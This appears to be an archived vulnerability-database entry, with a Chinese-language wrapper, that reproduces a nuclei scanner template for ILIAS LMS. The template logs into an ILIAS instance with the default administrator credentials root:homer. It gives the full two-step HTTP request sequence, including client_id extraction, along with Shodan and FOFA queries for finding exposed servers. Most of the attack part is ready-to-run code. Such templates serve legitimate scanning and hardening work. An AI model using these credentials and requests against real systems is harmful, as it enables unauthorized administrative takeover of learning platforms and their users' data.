---
title: 'ilias-default-login: ILIAS LMS - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: ilias
product: ILIAS LMS
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ilias/ilias-default-login.yaml
biupoc_url: https://poc.biu.life/ti/g_YQBEGNSckLL2M5sPLx-GdR3QOkvfxFcE0xIsgY4ZA0cfpQ1O19Bko0ZvXOsG_GHBiIrBoXAI1jpD5iVLjVG1eUDiJs9wqNWCI33yWB
references:
- https://s4e.io/tools/ilias-lms-default-admin-credentials-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/23525897823
- https://cloud.projectdiscovery.io/?template=ilias-default-login
- https://raw.githubusercontent.com/ILIAS-eLearning/ILIAS/release_10/docs/configuration/install.md
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.1
- https://cve.imfht.com/poc_detail/a06fea298d5963b524dbf3445790fa3cbb1acfc2
---

# ilias-default-login: ILIAS LMS - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/g_YQBEGNSckLL2M5sPLx-GdR3QOkvfxFcE0xIsgY4ZA0cfpQ1O19Bko0ZvXOsG_GHBiIrBoXAI1jpD5iVLjVG1eUDiJs9wqNWCI33yWB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ILIAS LMS
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

The ILIAS learning management system was found to be using default administrator credentials (root:homer). An attacker was able to gain full administrative access to manage courses, users, and system configuration.

## PoC

```yaml
id: ilias-default-login

info:
  name: ILIAS LMS - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
    The ILIAS learning management system was found to be using default administrator credentials (root:homer). An attacker was able to gain full administrative access to manage courses, users, and system configuration.
  reference:
    - https://www.ilias.de/
    - https://www.securityspace.com/smysecure/catid.html?id=1.3.6.1.4.1.25623.1.0.107313
  metadata:
    verified: true
    max-request: 2
    vendor: ilias
    product: ilias
    shodan-query: 'http.title:"Login to ILIAS"'
    fofa-query: 'title="Login to ILIAS"'
  tags: ilias,default-login,auth,lms

variables:
  username: "root"
  password: "homer"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /login.php HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "ILIAS", "username", "password")'
        condition: and

    extractors:
      - type: regex
        name: client_id
        part: body
        group: 1
        internal: true
        regex:
          - 'client_id=([a-zA-Z0-9_-]+)'

  - raw:
      - |
        POST /ilias.php?baseClass=ilStartUpGUI&cmd=post&fallbackCmd=doStandardAuthentication&client_id={{client_id}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}&cmd%5BdoStandardAuthentication%5D=Login

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 302'
          - '!contains(to_lower(header), "login.php")'
          - 'contains(to_lower(header), "ilias.php")'
        condition: and
# digest: 4a0a00473045022009e23de5660fe4a7ccfda929130648d911a796b0f7df7401bf4b711ec560435e022100a8bd86c5d887eca036e0dd99ca2fcf82544d9f22a52c9377ae5a3702fa57441c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_ilias-default-login-ilias-lms-default-admin-credentials.yaml`](../../pocs/2026/2026_ilias-default-login-ilias-lms-default-admin-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ilias/ilias-default-login.yaml
- https://s4e.io/tools/ilias-lms-default-admin-credentials-scanner
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/23525897823
- https://cloud.projectdiscovery.io/?template=ilias-default-login
- https://raw.githubusercontent.com/ILIAS-eLearning/ILIAS/release_10/docs/configuration/install.md
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.1
- https://cve.imfht.com/poc_detail/a06fea298d5963b524dbf3445790fa3cbb1acfc2
